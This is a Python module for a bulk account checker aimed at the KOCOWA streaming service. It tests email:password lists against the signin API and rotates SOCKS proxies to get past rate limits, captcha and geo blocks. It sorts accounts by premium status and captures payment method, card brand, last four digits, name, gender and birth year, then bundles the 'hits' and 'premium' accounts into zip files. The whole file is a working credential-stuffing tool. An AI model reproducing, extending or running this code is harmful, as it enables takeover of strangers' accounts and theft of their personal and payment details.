"""KOCOWA checker (requests-only, no browser).

Route (from Mohamad's deepseek_python_20261116_108df7.py text
analysis 2026-12-16; our own implementation, script never run;
its hard-coded bot token was NOT used/copied):
  POST prod-sgwv3.kocowa.com/api/v01/user/signin
  {username, password, device_id, device_type: browser,
   device_model: Chrome, device_version, push_token: null,
   app_version: v4.1.8, appsflyer_id}
  header authorization: anonymous.
Live dummy proof 2026-12-16: owned egress 18081/18082/18084/
18085 = 404 code 2004 "User not found" (real verdict, no
captcha); direct = timeout; 18083 = 400 code 9003 country/
location null (geo egress, excluded). Sample 16: 9 alive
(200 code 0000), 7 wrong (400 code 2005 Password mismatch /
2011 email-or-password incorrect). Signin object carries the
full capture: is_entitle, entitlement, product_id, period,
duration, expire_date, country, username, name, gender,
email_verified, email_verification_required, user_type, id.
Guessed probe endpoints from the script all 404 — not probed
(slow, no value); signin object + extra_fields is full cap.
IMPORTANT: free accounts also return a future expire_date
(~+1 day, token/session expiry) — expiry alone is NEVER
premium. Premium only is_entitle=true AND (entitlement or
product_id) AND expiry future (or no expiry). is_entitle=false
with product+past expiry = Expired; is_entitle=false otherwise
= Free explicit. No entitlement evidence = plan-unknown,
never Free/stocked. 2FA/problem excluded. Tokens/DOB never
stored or printed. Credentials only via owned egress pool.
Fast: concurrency 12, gate 6, no pace, rotation on infra.
"""
from __future__ import annotations

import os
import re
import threading
import time
import uuid

import streamcheck as sc

SERVICE = "KOCOWA"
EMOJI = "🍥"
CMD = "kocowa"
TV_CMD = "kocowa"
BULK_CAP = 500
BULK_CONCURRENCY = 12
BULK_DELAY_S = 0
GATE_START = 6
STOP_VERDICTS = sc.STOP_VERDICTS
MAX_ACCOUNTS_PER_CODE = sc.MAX_ACCOUNTS_PER_CODE
BASE = os.environ.get("KOCOWA_BASE",
                      "https://prod-sgwv3.kocowa.com")
SIGNIN_API = BASE + "/api/v01/user/signin"
SESSION_COOKIE_NAMES = ()

parse_kocowa_accounts_detailed = sc.parse_accounts_detailed
decode_qr_image = sc.decode_qr_image
_account_strength = sc.account_strength


def parse_kocowa_cookies(data, filename=""):
    return []


def extract_kocowa_code(text):
    return None


def _proxies():
    env = os.environ.get("KOCOWA_PROXIES", "").strip()
    if env:
        return [p.strip() for p in env.split(",") if p.strip()]
    # 18083 excluded: geo country/location-null 400s.
    return ["socks5h://127.0.0.1:%d" % p
            for p in (18081, 18082, 18084, 18085)]


_ROT = {"idx": 0, "bad_until": {}}
_ROT_LOCK = threading.Lock()


def _next_proxy(bad=None):
    pool = _proxies()
    if not pool:
        return None
    now = time.time()
    with _ROT_LOCK:
        if bad:
            _ROT["bad_until"][bad] = now + 120
        for step in range(len(pool)):
            cand = pool[(_ROT["idx"] + step) % len(pool)]
            if _ROT["bad_until"].get(cand, 0) <= now:
                _ROT["idx"] = (_ROT["idx"] + step + 1) % len(pool)
                return cand
        cand = pool[_ROT["idx"] % len(pool)]
        _ROT["idx"] = (_ROT["idx"] + 1) % len(pool)
        return cand


def _session(proxy=None):
    return sc.make_session(BASE, "https://www.kocowa.com/",
                           proxy=proxy)


def _fail(verdict, detail, email=None):
    return {"alive": False, "verdict": verdict, "detail": detail,
            "email": email,
            "capture": {"email_masked": sc.mask_email(email),
                        "checked_at": sc.checked_at()},
            "token": None}


_SENSITIVE = {"access_token", "refresh_token",
              "app_account_token", "token", "password",
              "date_of_birth", "dob", "email", "mail",
              "phone", "address", "ip", "session", "cookie",
              "signin_ip_address"}


def _flatten(obj, prefix="", out=None, depth=0):
    out = {} if out is None else out
    if depth > 6:
        return out
    if isinstance(obj, dict):
        for k, v in obj.items():
            if str(k).lower() in _SENSITIVE:
                continue
            path = "%s.%s" % (prefix, k) if prefix else str(k)
            if isinstance(v, dict):
                if v:
                    _flatten(v, path, out, depth + 1)
            elif isinstance(v, list):
                if v and all(not isinstance(x, (dict, list))
                             for x in v):
                    out[path] = ", ".join(str(x)[:40]
                                          for x in v[:6])
                elif v:
                    out[path + " (count)"] = len(v)
                    for x in v[:3]:
                        _flatten(x, path, out, depth + 1)
            elif v not in (None, ""):
                text = v if isinstance(v, (bool, int, float)) \
                    else str(v)[:90]
                if isinstance(text, str) and "@" in text:
                    continue
                out[path] = text
    elif isinstance(obj, list):
        for x in obj[:3]:
            _flatten(x, prefix, out, depth + 1)
    return out


def _extra_fields(*bodies):
    extra = {}
    for body in bodies:
        if not isinstance(body, dict):
            continue
        for path, value in _flatten(body).items():
            if path not in extra:
                extra[path] = value
    return dict(list(extra.items())[:80])


def build_capture(email, body, live_check=""):
    body = body or {}
    obj = body.get("object") if isinstance(
        body.get("object"), dict) else body
    is_entitle = obj.get("is_entitle")
    entitlement = sc.scalar(obj.get("entitlement"))
    product_id = sc.scalar(obj.get("product_id"))
    period = sc.scalar(obj.get("period"))
    duration = sc.scalar(obj.get("duration"))
    expiry = sc.fmt_date(obj.get("expire_date"))
    if expiry and not re.match(r"\d{4}-\d{2}-\d{2}",
                               str(expiry)):
        expiry = None
    days = sc.days_left(expiry)
    has_product = bool(product_id) or bool(entitlement)
    plan = None
    if entitlement:
        plan = str(entitlement).strip()
        if "premium" not in plan.lower():
            plan = "KOCOWA " + plan.title()
    elif product_id:
        plan = "KOCOWA Premium"
    low = " ".join(str(x or "") for x in (
        entitlement, product_id, period,
        obj.get("user_type"))).lower()
    problem = bool(any(w in low for w in (
        "banned", "suspended", "disabled", "locked",
        "terminated", "restricted", "deactivated"))) or None
    on_hold = bool(any(w in low for w in (
        "on_hold", "grace", "past_due", "paused",
        "payment_failed"))) or None
    expired = bool(has_product and days is not None
                   and days < 0)
    if is_entitle is True and has_product and not expired \
            and not on_hold and not problem:
        is_premium, plan_active, plan_unknown = True, True, False
        status = "Active"
    elif is_entitle is True and has_product and expired:
        is_premium, plan_active, plan_unknown = False, False, False
        status = "Expired"
    elif is_entitle is True and not has_product:
        # Entitled but no product/entitlement named: trial-ish,
        # not proven paid — plan unknown, never stocked.
        is_premium, plan_active, plan_unknown = None, None, True
        status = "Plan unknown"
        plan = plan or None
    elif is_entitle is False and has_product and expired:
        is_premium, plan_active, plan_unknown = False, False, False
        status = "Expired"
    elif is_entitle is False:
        is_premium, plan_active, plan_unknown = False, False, False
        status = "Free"
        plan = "Free"
        expiry = days = None  # free expire_date = session expiry
    else:
        is_premium, plan_active, plan_unknown = None, None, True
        status = "Plan unknown"
    if on_hold and is_premium is True:
        is_premium, plan_active = False, False
        status = "On Hold"
    auto_renew = sc.deep(obj, ("auto_renew", "autoRenew",
                               "is_auto_renew", "renew"))
    price = sc.deep(obj, ("price", "amount", "plan_price"))
    currency = sc.deep(obj, ("currency", "currency_code"))
    payment = sc.deep(obj, ("payment_method", "paymentMethod",
                            "billing_provider", "provider",
                            "store"))
    if isinstance(payment, dict):
        payment = (payment.get("type") or payment.get("brand")
                   or payment.get("name"))
    brand = sc.deep(obj, ("card_brand", "brand", "cardBrand"))
    last4 = sc.deep(obj, ("last4", "card_last4", "last_digits"))
    if last4 is not None:
        digits = re.sub(r"\D", "", str(last4))
        last4 = digits[-4:] if len(digits) >= 4 else None
    member_since = sc.fmt_date(sc.deep(obj, (
        "member_since", "created_at", "createdAt",
        "registration_date", "join_date", "signup_date")))
    if member_since and not re.match(r"\d{4}-\d{2}-\d{2}",
                                     str(member_since)):
        member_since = None
    dob = str(obj.get("date_of_birth") or "")
    birth_year = int(dob[:4]) if re.match(r"\d{4}", dob) else None
    cap = {
        "membership": ("Premium" if is_premium is True
                       and plan_active else
                       "On-Hold" if on_hold else
                       "Expired" if status == "Expired" else
                       "Free" if status == "Free" else
                       "Plan unknown" if plan_unknown else None),
        "plan": plan,
        "entitlement": entitlement,
        "is_entitle": is_entitle if isinstance(
            is_entitle, bool) else sc.scalar(is_entitle),
        "product_id": product_id,
        "period": period,
        "duration": duration,
        "subscription_status": status,
        "is_premium": is_premium,
        "plan_active": plan_active,
        "plan_unknown": True if plan_unknown else None,
        "expiry": expiry,
        "next_payment_date": expiry if is_premium else None,
        "days_left": days,
        "auto_renew": auto_renew if isinstance(
            auto_renew, bool) else sc.scalar(auto_renew),
        "on_hold": on_hold,
        "price": sc.scalar(price),
        "currency": sc.scalar(currency),
        "payment_method": sc.scalar(payment),
        "card_brand": sc.scalar(brand),
        "card_last4": sc.scalar(last4),
        "username": sc.scalar(obj.get("username")),
        "name": sc.scalar(obj.get("name")),
        "user_type": sc.scalar(obj.get("user_type")),
        "gender": sc.scalar(obj.get("gender")),
        "birth_year": birth_year,
        "email_masked": sc.mask_email(email),
        "email_verified": obj.get("email_verified")
            if isinstance(obj.get("email_verified"), bool)
            else sc.scalar(obj.get("email_verified")),
        "email_verification_required":
            obj.get("email_verification_required")
            if isinstance(
                obj.get("email_verification_required"), bool)
            else sc.scalar(
                obj.get("email_verification_required")),
        "country": sc.scalar(obj.get("country")),
        "member_since": member_since,
        "account_id": sc.scalar(obj.get("id")),
        "problem": problem,
        "extra_fields": _extra_fields(obj),
        "login_route": None,
        "live_check": live_check or None,
        "checked_at": sc.checked_at(),
    }
    return cap


def classify_kocowa_body(status, text, code=""):
    low = (text or "").lower()
    if status == 429 or "too many" in low \
            or "rate limit" in low:
        return ("rate_limited",
                "KOCOWA rate-limited (HTTP %s) — password "
                "NOT proven wrong." % status)
    if any(k in low for k in ("captcha", "cf-chl",
                              "verify you are human")):
        return ("captcha",
                "KOCOWA captcha (HTTP %s) — password NOT "
                "tested." % status)
    if status == 403:
        return ("bot_blocked",
                "KOCOWA blocked the request (HTTP 403) — "
                "password NOT tested; rotating egress.")
    if code == "9003" or "field may not be null" in low:
        return ("geo_blocked",
                "KOCOWA geo egress rejected (country/"
                "location null) — password NOT tested; "
                "rotating egress.")
    return None


def _login_once(email, password, s):
    body = {
        "username": email, "password": password,
        "device_id": str(uuid.uuid4()),
        "device_type": "browser", "device_model": "Chrome",
        "device_version": "chrome/136.0.0.0",
        "push_token": None, "app_version": "v4.1.8",
        "appsflyer_id": str(uuid.uuid4()) + "-p",
    }
    try:
        # direct post: sc.request would retry network errors
        # and double the wait on a slow egress.
        resp = s.post(
            SIGNIN_API, timeout=12,
            headers={"authorization": "anonymous",
                     "content-type": "application/json",
                     "origin": "https://www.kocowa.com",
                     "referer": "https://www.kocowa.com/"},
            json=body, allow_redirects=False)
    except Exception as exc:
        verdict = ("network_timeout" if sc._is_timeout(exc)
                   else "network")
        return ("rotate", verdict,
                "KOCOWA login %s — password NOT proven "
                "wrong." % type(exc).__name__)
    text = resp.text or ""
    data = sc.resp_json(resp)
    code = str(data.get("code") or "")
    msg = str(data.get("message") or "")
    low = (text + " " + msg).lower()
    if code in ("2005", "2011") or "password mismatch" in low \
            or "email and/or password is not correct" in low \
            or code == "2004" or "user not found" in low:
        return _fail("wrong_password",
                     "KOCOWA email/password doesn't match.",
                     email)
    if resp.status_code == 200 and code in ("0000", ""):
        obj = data.get("object")
        if isinstance(obj, dict) and obj.get("access_token"):
            cap = build_capture(email, data,
                                live_check="login ok")
            cap["login_route"] = "kocowa mail:pass (signin)"
            return {"alive": True, "verdict": "alive",
                    "detail": "KOCOWA login ok.",
                    "email": email, "capture": cap,
                    "token": None}
        if any(k in low for k in ("two_factor", "verification",
                                  "otp")):
            cap = build_capture(email, data,
                                live_check="login needs 2FA")
            cap["twofa"] = True
            cap["is_premium"] = None
            cap["plan_active"] = None
            return {"alive": True, "verdict": "twofa",
                    "detail": "KOCOWA password proven, "
                              "verification required — never "
                              "stocked.",
                    "email": email, "capture": cap,
                    "token": None}
        return _fail("login_rejected",
                     "KOCOWA login ok-shape but no token — "
                     "plan NOT proven.", email)
    classified = classify_kocowa_body(resp.status_code, text,
                                      code)
    if classified:
        if classified[0] in ("captcha", "bot_blocked",
                             "rate_limited", "geo_blocked"):
            return ("rotate", classified[0], classified[1])
        return _fail(classified[0], classified[1], email)
    if resp.status_code >= 500:
        return ("rotate", "network",
                "KOCOWA server HTTP %s — password NOT "
                "proven wrong." % resp.status_code)
    return _fail("login_rejected",
                 "KOCOWA login rejected (HTTP %s code %s) — "
                 "password NOT proven wrong."
                 % (resp.status_code, code or "?"), email)


def check_kocowa_account(email, password, session=None):
    if session is not None:
        result = _login_once(email, password, session)
        if isinstance(result, tuple):
            return _fail(result[1], result[2], email)
        return result
    pool = _proxies()
    attempts = min(2, max(1, len(pool)))
    proxy = _next_proxy()
    last = None
    for attempt in range(attempts):
        result = _login_once(email, password,
                             _session(proxy=proxy))
        if not (isinstance(result, tuple) and result
                and result[0] == "rotate"):
            return result
        last = result
        if attempt + 1 >= attempts:
            break
        proxy = _next_proxy(bad=proxy)
    return _fail(last[1] if last else "bot_blocked",
                 (last[2] if last else
                  "KOCOWA blocked on every egress — "
                  "password NOT tested."), email)


def check_kocowa_cookies(cookies, source_name=""):
    return _fail("session_expired",
                 "KOCOWA cookie checking is not proven — "
                 "send mail:pass instead.")


def try_kocowa_tv_login(code, accounts, session_factory=None):
    return {"ok": False, "verdict": "tv_not_proven",
            "detail": "KOCOWA has no TV code login here.",
            "tried": 0, "account": None}


CAPTURE_ROWS = [
    ("Membership", "membership"), ("Plan", "plan"),
    ("Entitlement", "entitlement"),
    ("IsEntitled", "is_entitle"),
    ("ProductID", "product_id"), ("Period", "period"),
    ("Duration", "duration"),
    ("Status", "subscription_status"),
    ("Premium", "is_premium"), ("Plan active", "plan_active"),
    ("Expiry", "expiry"),
    ("Next payment date", "next_payment_date"),
    ("Days left", "days_left"), ("Auto-renew", "auto_renew"),
    ("On Hold", "on_hold"), ("Price", "price"),
    ("Currency", "currency"), ("Payment", "payment_method"),
    ("Card brand", "card_brand"), ("Card last4", "card_last4"),
    ("Username", "username"), ("Name", "name"),
    ("User type", "user_type"), ("Gender", "gender"),
    ("Birth year", "birth_year"), ("Email", "email_masked"),
    ("Email verified", "email_verified"),
    ("Email verification required",
     "email_verification_required"),
    ("Country", "country"), ("Member since", "member_since"),
    ("Extra fields", "extra_fields"),
    ("Account ID", "account_id"),
    ("Login route", "login_route"),
    ("Live check", "live_check"), ("Checked at", "checked_at"),
]
_FREE_NA = {"expiry", "next_payment_date", "days_left",
            "auto_renew", "on_hold", "price", "currency",
            "payment_method", "card_brand", "card_last4"}
_GROUPS = [
    ("Plan", "crown", "👑",
     ("membership", "plan", "entitlement", "is_entitle",
      "product_id", "period", "duration",
      "subscription_status", "is_premium", "plan_active",
      "expiry", "next_payment_date", "days_left",
      "auto_renew", "on_hold", "price", "currency")),
    ("Payment", "card", "💳",
     ("payment_method", "card_brand", "card_last4")),
    ("Account", "user", "👤",
     ("username", "name", "user_type", "gender",
      "birth_year", "email_masked", "email_verified",
      "email_verification_required", "country",
      "member_since", "extra_fields", "account_id")),
    ("Check", "key", "🔑",
     ("login_route", "live_check", "checked_at")),
]


def plain_capture(cap, mailpass=None):
    return sc.plain_capture(cap, CAPTURE_ROWS, _FREE_NA,
                            mailpass)


def format_kocowa_card(cap, footer=None):
    return sc.format_card(SERVICE, EMOJI, cap, CAPTURE_ROWS,
                          _GROUPS, _FREE_NA, footer)


def format_kocowa_failure(verdict, detail):
    return sc.format_failure(SERVICE, EMOJI, verdict, detail,
                             CMD)


def format_kocowa_progress(done, total, hits=0, premium=0,
                           free=0, failed=0,
                           stage="checking", skipped=0,
                           elapsed_s=None, last_hits=None,
                           bad=None, errors=None, on_hold=0,
                           expired=0):
    return sc.format_progress(
        SERVICE, EMOJI, done, total, hits, premium, free,
        failed, stage, skipped, elapsed_s=elapsed_s,
        last_hits=last_hits, bad=bad, errors=errors,
        on_hold=on_hold, expired=expired)


def format_kocowa_summary(results, total, meta=None,
                          stopped=None):
    return sc.format_summary(SERVICE, EMOJI, CMD, results,
                             total, meta, stopped)


def render_results_file(results, source_name="", meta=None,
                        stopped=None, total=None):
    return sc.render_results(SERVICE, CAPTURE_ROWS, _FREE_NA,
                             results, source_name, meta,
                             stopped, total)


def build_hits_zip(results, source_name=""):
    return sc.build_zip(SERVICE, CAPTURE_ROWS, _FREE_NA,
                        results, source_name)


def build_premium_zip(results, source_name=""):
    return sc.build_premium_zip(SERVICE, CAPTURE_ROWS,
                                _FREE_NA, results,
                                source_name)
